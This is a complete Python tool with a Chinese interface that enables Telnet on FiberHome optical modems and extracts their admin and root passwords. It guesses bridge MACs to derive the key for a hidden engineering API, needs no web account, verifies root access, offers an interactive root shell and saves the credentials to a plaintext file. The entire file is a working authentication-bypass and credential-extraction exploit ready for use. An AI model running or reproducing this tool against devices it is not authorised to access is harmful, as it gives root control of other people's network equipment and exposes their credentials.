                       

import contextlib
import io
import json
import os
import re
import socket
import subprocess
import sys
import threading
import time

                        
if sys.platform == "win32":
    try:
        sys.stdout.reconfigure(encoding="utf-8")
        sys.stderr.reconfigure(encoding="utf-8")
    except Exception:
        pass
    try:
        os.system("")
    except Exception:
        pass

                                                           

def ensure_dependencies(json_mode=False):
    deps_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".fh_deps")
    known_dirs = [
        deps_dir,
        os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "fh_tool_pkg"),
    ]
    for d in reversed(known_dirs):
        if os.path.isdir(d) and d not in sys.path:
            sys.path.insert(0, d)

    def try_import():
        import fh_tool_cli              
        import cryptography              
        import requests              

    try:
        try_import()
        return
    except ImportError:
        pass

                                             
    devnull = subprocess.DEVNULL if not json_mode else subprocess.PIPE
    if not json_mode:
        print("[依赖] 未检测到 fh_tool-cli，正在自动安装到本地目录（仅需一次）...")
    try:
        subprocess.check_call(
            [sys.executable, "-m", "pip", "install", "--target", deps_dir, "fh_tool-cli"],
            stdout=devnull, stderr=devnull,
        )
    except subprocess.CalledProcessError as e:
        raise RuntimeError(
            f"依赖 fh_tool-cli 自动安装失败（退出码 {e.returncode}）。"
            "请检查电脑是否能访问互联网，或手动执行: pip install fh_tool-cli"
        )

    if deps_dir not in sys.path:
        sys.path.insert(0, deps_dir)
    for mod_name in list(sys.modules.keys()):
        if mod_name.startswith(("fh_tool_cli", "cryptography", "requests")):
            del sys.modules[mod_name]
    try_import()

try:
    ensure_dependencies(json_mode=("--json" in sys.argv))
except Exception as e:
    msg = f"依赖准备失败：{e}"
    if "--json" in sys.argv:
        print(json.dumps({"success": False, "stage": "install_deps", "reason": msg}, ensure_ascii=False))
    else:
        print(f"[失败] {msg}")
    sys.exit(1)

import requests              
import logging              
logging.getLogger().setLevel(logging.WARNING)
from fh_tool_cli.backends.fh_tool import fh_tool_call, api_payload              

                                                            

def clean_ip_input(raw: str) -> str:
    s = (raw or "").strip()
    s = re.sub(r"^https?://", "", s, flags=re.I)
    s = s.split("/")[0]
                                        
    if ":" in s and not s.count(":") > 1:
        host, p = s.split(":", 1)
        if p != "80":
            pass
        s = host
    return s.strip()

def is_valid_ipv4(ip: str) -> bool:
    parts = ip.split(".")
    if len(parts) != 4:
        return False
    try:
        return all(0 <= int(p) <= 255 and p.isdigit() for p in parts)
    except ValueError:
        return False

def normalize_mac(raw: str) -> str:
    mac = re.sub(r"[^0-9A-Fa-f]", "", raw or "").upper()
    if len(mac) != 12:
        raise ValueError(f"MAC 格式错误（应为 12 位十六进制字符，如 90:83:7E:85:22:80 或 90837E852280），您输入的是: '{raw}'")
    return mac

def pretty_mac(mac: str) -> str:
    return ":".join(mac[i:i + 2] for i in range(0, 12, 2))

def mac_offset(mac12: str, delta: int) -> str:
    val = int(mac12, 16) + delta
    if val < 0 or val > 0xFFFFFFFFFFFF:
        return mac12
    return f"{val:012X}"

def get_arp_mac(ip: str):
    for cmd, enc in [(["arp", "-a", ip], "gbk"), (["arp", "-a"], "gbk")]:
        try:
            out = subprocess.check_output(cmd, stderr=subprocess.DEVNULL, timeout=5).decode(
                enc, errors="ignore"
            )
            for line in out.splitlines():
                if ip in line:
                    m = re.search(r"([0-9A-Fa-f]{2}[-:]){5}[0-9A-Fa-f]{2}", line)
                    if m:
                        return normalize_mac(m.group(0))
        except Exception:
            continue
    return None

def build_candidate_macs(primary_mac: str | None, arp_mac: str | None) -> list[str]:
    cands: list[str] = []

    def add(m):
        if m and m not in cands:
            cands.append(m)

                          
    for base in [primary_mac, arp_mac]:
        if not base:
            continue
        add(base)
        for delta in [1, -1, 2, -2, 3, -3, 4, -4, 5, -5,
                      6, -6, 7, -7, 8, -8, 9, -9, 10, -10]:
            add(mac_offset(base, delta))
    return cands

                                                                                        

def step_check_connectivity(ip: str):
    ports_open = []
    last_err = ""
    for port in (80, 8080, 443):
        try:
            with socket.create_connection((ip, port), timeout=3):
                ports_open.append(port)
        except socket.timeout:
            last_err = f"连接 {ip}:{port} 超时"
        except ConnectionRefusedError:
            last_err = f"{ip}:{port} 拒绝连接"
        except OSError as e:
            last_err = f"网络不可达 ({e})"
    if not ports_open:
        return False, None, (
            f"无法连接到管理地址 {ip}。最后一次探测错误：{last_err}。"
            f"请检查：①电脑是否连接了该光猫的 Wi-Fi 或网线；②管理地址 IP 是否输入正确；③是否被本机防火墙/安全软件断网拦截。"
        )
    return True, {"open_ports": ports_open}, ""

def step_web_login_check(ip: str, user: str, password: str):
    s = requests.Session()
    base = f"http://{ip}"
    try:
        r1 = s.get(f"{base}/cgi-bin/ajax?ajaxmethod=get_login_user&_={int(time.time()*1000)}", timeout=8)
        j1 = r1.json()
        sid = j1.get("sessionid", "")
    except requests.RequestException as e:
        return False, None, f"请求 Web 后台登录初始化接口失败（网络错误：{e}）"
    except ValueError:
        return False, None, f"Web 后台返回内容不是合法 JSON（HTTP {r1.status_code}），可能访问到了其他设备"

    pwd_b64 = __import__("base64").b64encode(password.encode("utf-8")).decode("ascii")
    try:
        r2 = s.post(
            f"{base}/cgi-bin/ajax",
            data={
                "ajaxmethod": "do_login",
                "username": user,
                "password": pwd_b64,
                "page": "1",
                "sessionid": sid,
                "_": str(int(time.time() * 1000)),
            },
            headers={"Content-Type": "application/x-www-form-urlencoded", "Referer": f"{base}/html/main_CM.html"},
            timeout=8,
        )
        j2 = r2.json()
    except Exception as e:
        return False, None, f"发送后台登录请求失败或响应解析异常：{e}"

                                                         
    login_result = j2.get("login_result")
    session_valid = j2.get("session_valid")
    if (login_result is not None and str(login_result) != "0") or (login_result is None and session_valid == 0):
        reason = f"Web 后台用户名或密码错误（后台返回 login_result={login_result}, session_valid={session_valid}）。请核对账号大小写与密码"
        return False, j2, reason

                        
    try:
        r3 = s.get(f"{base}/cgi-bin/ajax?ajaxmethod=get_login_user&_={int(time.time()*1000)}", timeout=8)
        j3 = r3.json()
    except Exception:
        j3 = {}

    sv = j3.get("session_valid")
    role_code = str(j3.get("login_user", ""))
    if sv == 0 and session_valid != 1:
        return False, j3, f"后台登录未建立有效会话（session_valid={sv}），通常为账号或密码不匹配，返回详情：{j2}"

    if role_code == "2":
        role_desc = "超级管理员（admin）"
    elif role_code == "1":
        role_desc = "普通用户"
    else:
        role_desc = f"已登录（角色标识 login_user={role_code or '未知'}）"
    return True, {"role_code": role_code, "role_desc": role_desc}, ""

def step_match_fh_key(ip: str, candidates: list[str]):
    if not candidates:
        return False, None, "没有可用的候选 MAC（自动 ARP 未获取到且未手动输入 MAC），无法派生加密密钥。"

    stats = {"http_400": 0, "decrypt_fail": 0, "timeout": 0, "other_http": 0, "other": 0}
    for port in (80, 8080):
        for mac in candidates:
            try:
                                                      
                info = fh_tool_call(ip, mac, api_payload("GetTelnetInfo", None), 4, port=port)
                if isinstance(info, dict) and info.get("result") == 0 and info.get("info2"):
                    return True, {"mac": mac, "port": port, "info": info}, ""
                else:
                    stats["other"] += 1
            except Exception as e:
                msg = str(e)
                if "HTTP 400" in msg:
                    stats["http_400"] += 1
                elif "解密失败" in msg or "MAC 可能不匹配" in msg:
                    stats["decrypt_fail"] += 1
                elif "无法连接" in msg or "timed out" in msg.lower() or "timeout" in msg.lower():
                    stats["timeout"] += 1
                elif "HTTP " in msg:
                    stats["other_http"] += 1
                else:
                    stats["other"] += 1

    if stats["decrypt_fail"] > 0 and stats["http_400"] == 0:
        reason = (
            f"加密密钥匹配失败（已尝试 {len(candidates)} 个候选 MAC）："
            "服务端返回了密文但本地无法解密，说明输入的 MAC 不是光猫实际的桥 MAC（brmac）。"
            "请手动指定光猫贴纸/后台上的准确桥 MAC（--mac 参数）后重试。"
        )
    elif stats["http_400"] > 0:
        reason = (
            f"工程接口拒绝了请求（HTTP 400 共 {stats['http_400']} 次，解密失败 {stats['decrypt_fail']} 次）。"
            "可能原因：①MAC 不正确导致密文无法被光猫解析；②该固件版本已关闭/裁剪 TelnetEnable 或 GetTelnetInfo 功能。"
        )
    elif stats["timeout"] == len(candidates) * 2:
        reason = f"访问 /fh_tool/api 全部超时（80 和 8080 端口均无响应），请确认电脑与光猫 {ip} 处于同一二层网络且工程接口未被屏蔽。"
    else:
        reason = f"未能通过 /fh_tool/api 匹配到密钥，各错误统计：{stats}。请核对 MAC 与光猫 IP。"
    return False, None, reason

def step_enable_telnet(ip: str, port: int, mac: str):
    try:
        res = fh_tool_call(ip, mac, api_payload("TelnetEnable", {"telnet": "1"}), 8, port=port)
    except Exception as e:
        return False, None, f"调用 TelnetEnable 接口异常：{e}"
    if not isinstance(res, dict):
        return False, None, f"TelnetEnable 返回格式异常：{res}"
    if str(res.get("result")) != "0":
        return False, res, (
            f"光猫拒绝开启 Telnet（TelnetEnable 返回 result={res.get('result')}）。"
            "该固件可能禁用了 Telnet 功能或需额外工程模式授权。"
        )
    return True, res, ""

def step_read_passwords(ip: str, port: int, mac: str):
    try:
        info = fh_tool_call(ip, mac, api_payload("GetTelnetInfo", None), 8, port=port)
    except Exception as e:
        return False, None, f"调用 GetTelnetInfo 读取密码失败：{e}"
    if not isinstance(info, dict):
        return False, None, f"GetTelnetInfo 返回非字典格式：{info}"
    if str(info.get("result")) != "0":
        return False, info, f"GetTelnetInfo 返回 result={info.get('result')}（非 0），未能读取到密码。"
    missing = [k for k in ("info1", "info2", "info4") if not info.get(k)]
    if missing:
        return False, info, f"GetTelnetInfo 返回字段缺失 {missing}（原始返回：{info}），固件未完整下发登录或 su 密码。"
    return True, info, ""

def wait_telnet_port(ip: str, port: int = 23, timeout_sec: float = 12.0):
    end = time.time() + timeout_sec
    last_err = ""
    while time.time() < end:
        try:
            with socket.create_connection((ip, port), timeout=1.0):
                return True, ""
        except socket.timeout:
            last_err = f"连接 {ip}:{port} 超时"
        except ConnectionRefusedError:
            last_err = "端口拒绝连接（Connection refused，telnetd 尚未监听）"
        except OSError as e:
            last_err = f"网络错误：{e}"
        time.sleep(0.5)
    return False, (
        f"开启接口返回成功，但 {ip}:{port} 在 {int(timeout_sec)} 秒内仍无法连接（最后状态：{last_err}）。"
        "请检查本机杀毒软件/Windows 防火墙是否拦截了 Telnet 出站连接，或光猫内部 telnetd 启动受限。"
    )

                                                                       

IAC_RE = re.compile(rb"\xff[\xfb-\xfe].|\xff\xfa.*?\xff\xf0|\xff\xf0|\xff[\xf0-\xff]", re.S)

def clean_telnet_bytes(data: bytes) -> str:
    return IAC_RE.sub(b"", data).decode("utf-8", errors="ignore")

def recv_until(sock: socket.socket, keywords: list[str], timeout: float = 6.0) -> str:
    sock.settimeout(0.3)
    buf = b""
    end = time.time() + timeout
    while time.time() < end:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
            text = clean_telnet_bytes(buf)
            if any(k in text for k in keywords):
                return text
        except socket.timeout:
            continue
        except OSError:
            break
    return clean_telnet_bytes(buf)

def verify_telnet_and_root(ip: str, user: str, password: str, su_cmd: str, su_pass: str):
    try:
        s = socket.create_connection((ip, 23), timeout=8)
    except socket.timeout:
        return False, None, f"Telnet 连接 {ip}:23 超时。"
    except OSError as e:
        return False, None, f"Telnet 连接 {ip}:23 失败（{e}）。"

    try:
        recv_until(s, ["login:", "Login:"], timeout=6)
        s.sendall((user + "\r\n").encode())
        out = recv_until(s, ["Password:", "password:"], timeout=6)
        if "assword" not in out:
            return False, None, f"发送用户名后未收到密码提示（可能 Telnet 服务状态异常），收到：{out.strip()[-150:]}"

        s.sendall((password + "\r\n").encode())
        out = recv_until(s, ["$", "#", "incorrect", "invalid", "failed"], timeout=6)
        if "$" not in out and "#" not in out:
            detail = out.strip()[-120:] or "无响应"
            if "incorrect" in out.lower() or "failed" in out.lower() or "invalid" in out.lower():
                return False, None, f"Telnet 登录失败：用户名或密码错误（设备返回：{detail}）"
            return False, None, f"Telnet 登录后未进入 shell，设备返回：{detail}"

                  
        s.sendall(((su_cmd or "su") + "\r\n").encode())
        out = recv_until(s, ["Password:", "#", "not found", "permission"], timeout=6)
        if "not found" in out.lower():
            return False, None, f"设备不支持 {su_cmd} 提权命令：{out.strip()[-120:]}"
        if "Password:" in out:
            s.sendall((su_pass + "\r\n").encode())
            out2 = recv_until(s, ["#", "$", "incorrect", "failure", "sorry"], timeout=6)
            combined = out2
            if "incorrect" in combined.lower() or "failure" in combined.lower() or "sorry" in combined.lower():
                return False, {"telnet_login_ok": True}, f"Telnet 登录成功，但 su (root) 提权密码错误（设备返回：{combined.strip()[-120:]}）。"
        elif "#" not in out and "$" in out:
            pass

        s.sendall(b"id\r\n")
        time.sleep(0.6)
        out_id = recv_until(s, ["#"], timeout=5)
        for line in out_id.splitlines():
            if "uid=0" in line:
                return True, {"telnet_login_ok": True, "root_verified": True, "id_output": line.strip()}, ""
        return False, {"telnet_login_ok": True, "root_verified": False}, (
            f"Telnet 登录成功且已执行 su，但 id 检查未返回 uid=0（返回：{out_id.strip()[-150:]}），提权未生效。"
        )
    finally:
        try:
            s.sendall(b"exit\r\nexit\r\n")
        except Exception:
            pass
        s.close()

def interactive_root_shell(ip: str, user: str, password: str, su_cmd: str, su_pass: str):
    import msvcrt
    s = socket.create_connection((ip, 23), timeout=10)
    recv_until(s, ["login:", "Login:"], timeout=6)
    s.sendall((user + "\r\n").encode())
    recv_until(s, ["Password:"], timeout=6)
    s.sendall((password + "\r\n").encode())
    recv_until(s, ["$", "#"], timeout=6)
    s.sendall(((su_cmd or "su") + "\r\n").encode())
    out = recv_until(s, ["Password:", "#"], timeout=6)
    if "Password:" in out:
        s.sendall((su_pass + "\r\n").encode())
        time.sleep(0.5)

    s.settimeout(0.3)
    try:
        while True:
            if not s.recv(4096):
                break
    except Exception:
        pass
    s.settimeout(None)
    print("\n已进入交互式 root shell，输入 exit 回车退出。\n")

    stop_flag = threading.Event()

    def reader():
        try:
            while not stop_flag.is_set():
                data = s.recv(4096)
                if not data:
                    break
                os.write(sys.stdout.fileno(), IAC_RE.sub(b"", data))
        except Exception:
            pass
        finally:
            stop_flag.set()

    threading.Thread(target=reader, daemon=True).start()
    try:
        while not stop_flag.is_set():
            ch = msvcrt.getch()
            if ch in (b"\x00", b"\xe0"):
                ch2 = msvcrt.getch()
                seq = {b"H": b"\x1b[A", b"P": b"\x1b[B", b"M": b"\x1b[C", b"K": b"\x1b[D"}.get(ch2, b"")
                if seq:
                    s.sendall(seq)
                continue
            s.sendall(b"\r\n" if ch == b"\r" else ch)
    except KeyboardInterrupt:
        pass
    finally:
        stop_flag.set()
        s.close()

                                                             

def collect_inputs(args) -> dict:
    non_inter = args.non_interactive or args.json
    ip_raw = args.ip
    mac_raw = args.mac
    user_raw = args.user
    pass_raw = args.password

    if not non_inter:
        print("=" * 60)
        print(" 烽火光猫一键开启 Telnet 获取 Root 密码（支持普通用户/无后台账号）")
        print(" 提示：所有项均可直接按回车使用默认值/自动获取")
        print("=" * 60)
        ip_raw = input(f"1. 请输入管理地址 [默认 {args.ip}]: ").strip() or args.ip
        mac_raw = input("2. 请输入光猫 MAC 地址 [直接回车自动从 ARP 获取]: ").strip()
        print("3. 可选：输入 Web 后台用户名和密码（用于验证后台账号；不填也能开 Telnet）")
        user_raw = input("   请输入用户名 [直接回车跳过]: ").strip()
        pass_raw = input("   请输入密码 [直接回车跳过]: ").strip()
        print("\n" + "-" * 60)

                                      
    if (user_raw and not pass_raw) or (pass_raw and not user_raw):
        return {
            "valid": False,
            "reason": "用户名和密码必须成对填写（当前只填写了其中一项，另一项为空）。请补全或两项都留空跳过。",
        }

    ip = clean_ip_input(ip_raw)
    if not is_valid_ipv4(ip):
        return {"valid": False, "reason": f"管理地址 IP 格式不正确：'{ip_raw}'（支持纯 IP 如 192.168.1.1 或 http://192.168.1.1）"}

    mac = None
    if mac_raw:
        try:
            mac = normalize_mac(mac_raw)
        except ValueError as e:
            return {"valid": False, "reason": str(e)}

    return {"valid": True, "ip": ip, "mac": mac, "user": user_raw or "", "password": pass_raw or ""}

def run_task(inputs: dict, log=lambda msg: print(msg, flush=True)):
    ip = inputs["ip"]
    steps = []

    def record(name, ok, reason=""):
        steps.append({"step": name, "success": ok, "reason": reason})
        if reason:
            log(f"   结果: {'✅ 成功' if ok else '❌ 失败原因：' + reason}")

                 
    log(f"[1] 检查管理地址 {ip} 网络连通性...")
    ok, cdata, reason = step_check_connectivity(ip)
    record("网络连通检查", ok, reason)
    if not ok:
        return {"success": False, "stage": "connectivity", "reason": reason, "steps": steps}

                              
    web_info = {"checked": False}
    if inputs["user"] and inputs["password"]:
        log(f"[2] 验证 Web 后台账号 '{inputs['user']}' 的登录情况...")
        wok, wdata, wreason = step_web_login_check(ip, inputs["user"], inputs["password"])
        web_info = {"checked": True, "success": wok}
        if wok:
            web_info.update(wdata)
            record("Web后台账号验证", True)
            log(f"   后台账号验证成功：{wdata['role_desc']}")
            if wdata.get("role_code") == "1":
                log("   提示：您输入的是普通用户角色，但下面开启 Telnet 依然不受影响。")
        else:
            record("Web后台账号验证（可选项，不阻断主流程）", False, wreason)
            web_info["reason"] = wreason
            log("   注意：后台账号验证未通过，但开启 Telnet 不依赖它，继续执行主流程。")
    else:
        log("[2] 未填写后台用户名密码，跳过 Web 登录验证（采用免账号工程接口）。")

                              
    log("[3] 正在获取 MAC 并匹配工程接口加密密钥...")
    arp_mac = get_arp_mac(ip)
    if arp_mac:
        log(f"   自动从 ARP 读取到网关 MAC: {pretty_mac(arp_mac)}")
    if not inputs["mac"] and not arp_mac:
        reason = "未手动输入 MAC，且系统 ARP 表中也未能获取到网关 MAC，无法计算加密密钥。请手动输入 MAC 后重试。"
        record("MAC获取与密钥匹配", False, reason)
        return {"success": False, "stage": "get_mac", "reason": reason, "web_login": web_info, "steps": steps}

    candidates = build_candidate_macs(inputs["mac"], arp_mac)
    kok, kdata, kreason = step_match_fh_key(ip, candidates)
    if not kok:
        record("加密密钥匹配", False, kreason)
        return {"success": False, "stage": "match_mac_key", "reason": kreason, "web_login": web_info, "steps": steps}

    fh_mac, fh_port, info = kdata["mac"], kdata["port"], kdata["info"]
    record("加密密钥匹配", True)
    log(f"   密钥匹配成功（桥 MAC: {pretty_mac(fh_mac)}，通信端口: {fh_port}），并已初步读取到密码。")
    if inputs["mac"] and fh_mac != inputs["mac"]:
        log(f"   提示：您手动输入的 MAC ({pretty_mac(inputs['mac'])}) 与光猫密钥不匹配，已由自动 ARP 网关 MAC 兜底匹配成功。")

                       
    log("[4] 调用 TelnetEnable 开启 Telnet 服务...")
    eok, edata, ereason = step_enable_telnet(ip, fh_port, fh_mac)
    record("开启Telnet服务", eok, ereason)
    if not eok:
        return {"success": False, "stage": "enable_telnet", "reason": ereason, "web_login": web_info, "steps": steps}

                   
    rok, rdata, rreason = step_read_passwords(ip, fh_port, fh_mac)
    if not rok:
        record("读取Telnet/root密码", False, rreason)
        return {"success": False, "stage": "read_passwords", "reason": rreason, "web_login": web_info, "steps": steps}
    info = rdata

                        
    log("[5] 检测 Telnet 23 端口是否已开放...")
    pok, preason = wait_telnet_port(ip, 23, timeout_sec=12)
    record("23端口开放检测", pok, preason)
    if not pok:
        return {
            "success": False, "stage": "port_23_check", "reason": preason,
            "telnet": {"ip": ip, "port": 23, "username": info["info1"], "password": info["info2"]},
            "root_su": {"command": info.get("info3") or "su", "password": info.get("info4")},
            "web_login": web_info, "steps": steps,
        }

                                      
    tel_user = info["info1"]
    tel_pass = info["info2"]
    su_cmd = info.get("info3") or "su"
    su_pass = info["info4"]

    log("[6] 使用读到的账号密码自动登录 Telnet 并执行 su 验证 root...")
    vok, vdata, vreason = verify_telnet_and_root(ip, tel_user, tel_pass, su_cmd, su_pass)
    record("Telnet登录与su(root)权限验证", vok, vreason)

    result = {
        "success": vok,                                                     
        "stage": "done" if vok else "verify_root",
        "reason": "成功：Telnet 已开启，admin 与 root(su) 密码获取成功，且 root 权限登录验证通过。" if vok else vreason,
        "telnet": {"ip": ip, "port": 23, "username": tel_user, "password": tel_pass},
        "root_su": {"command": su_cmd, "password": su_pass},
        "matched_mac": pretty_mac(fh_mac),
        "web_login": web_info,
        "steps": steps,
    }
    if vdata:
        result.update(vdata)
    return result

def main():
    import argparse
    parser = argparse.ArgumentParser(description="一键开启烽火光猫 Telnet 并获取 admin / root(su) 密码")
    parser.add_argument("--ip", default="192.168.1.1", help="光猫管理地址（默认 192.168.1.1）")
    parser.add_argument("--mac", default=None, help="光猫 MAC（可选，不填自动 ARP 获取）")
    parser.add_argument("--user", default=None, help="可选：Web 后台用户名（用于校验后台登录，可普通用户）")
    parser.add_argument("--password", default=None, help="可选：Web 后台密码（配合 --user 使用）")
    parser.add_argument("--json", action="store_true", help="以纯 JSON 格式输出结果与失败原因，供程序调用")
    parser.add_argument("--non-interactive", action="store_true", help="非交互模式（不提示输入，直接用参数/默认值）")
    parser.add_argument("--shell", action="store_true", help="成功后直接进入交互式 root shell")
    args = parser.parse_args()

    log = (lambda msg: None) if args.json else (lambda msg: print(msg, flush=True))
    inputs = collect_inputs(args)

    if not inputs["valid"]:
        result = {
            "success": False,
            "stage": "input_validation",
            "reason": "输入校验失败：" + inputs["reason"],
            "steps": [{"step": "参数输入校验", "success": False, "reason": inputs["reason"]}],
        }
    else:
        with contextlib.redirect_stdout(io.StringIO()) if args.json else contextlib.nullcontext():
            result = run_task(inputs, log=log)

    if args.json:
        print(json.dumps(result, ensure_ascii=False, indent=2))
    else:
        print("\n" + "=" * 60)
        if result["success"]:
            t, r = result["telnet"], result["root_su"]
            print(" 【最终结果：全部成功】")
            print("-" * 60)
            print(f"  Telnet 地址      : {t['ip']}:{t['port']}")
            print(f"  admin 登录账号   : {t['username']}")
            print(f"  admin 登录密码   : {t['password']}")
            print(f"  root 提权命令    : {r['command']}")
            print(f"  root su 密码     : {r['password']}")
            if result.get("id_output"):
                print(f"  root 验证结果    : {result['id_output']}")
            print("-" * 60)
            web = result.get("web_login") or {}
            if web.get("checked") and not web.get("success"):
                print(f" 备注：您输入的 Web 后台账号验证未通过（不影响上面已获取的 Telnet/root 密码）")
                print(f"       失败原因：{web.get('reason')}")

                    
            save_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "telnet_root密码.txt")
            try:
                with open(save_path, "w", encoding="utf-8") as f:
                    f.write(
                        f"光猫 IP: {t['ip']}\nTelnet 端口: 23\n"
                        f"登录用户名: {t['username']}\n登录密码: {t['password']}\n"
                        f"提权命令: {r['command']}\nsu (root) 密码: {r['password']}\n"
                    )
                print(f" 凭据已保存至: {save_path}")
            except Exception as e:
                print(f" （提示：写入凭据备份文件失败：{e}，请手动记录上方密码）")
        else:
            print(" 【最终结果：失败】")
            print("-" * 60)
            print(f" 失败阶段    : {result.get('stage')}")
            print(f" 具体失败原因: {result.get('reason')}")
            if result.get("telnet"):
                print(" 提示：虽然最后验证失败，但已读到的 Telnet 密码如下（可手动尝试登录）：")
                print(f"   Telnet: {result['telnet']['username']} / {result['telnet']['password']}")
            print(" 各步骤明细  :")
            for st in result.get("steps", []):
                mark = "✅" if st["success"] else "❌"
                extra = f" —— {st['reason']}" if st.get("reason") else ""
                print(f"   {mark} {st['step']}{extra}")
        print("=" * 60)

    if args.shell and result.get("telnet"):
        t, r = result["telnet"], result["root_su"]
        interactive_root_shell(t["ip"], t["username"], t["password"], r["command"], r["password"])

    sys.exit(0 if result["success"] else 1)

if __name__ == "__main__":
    main()
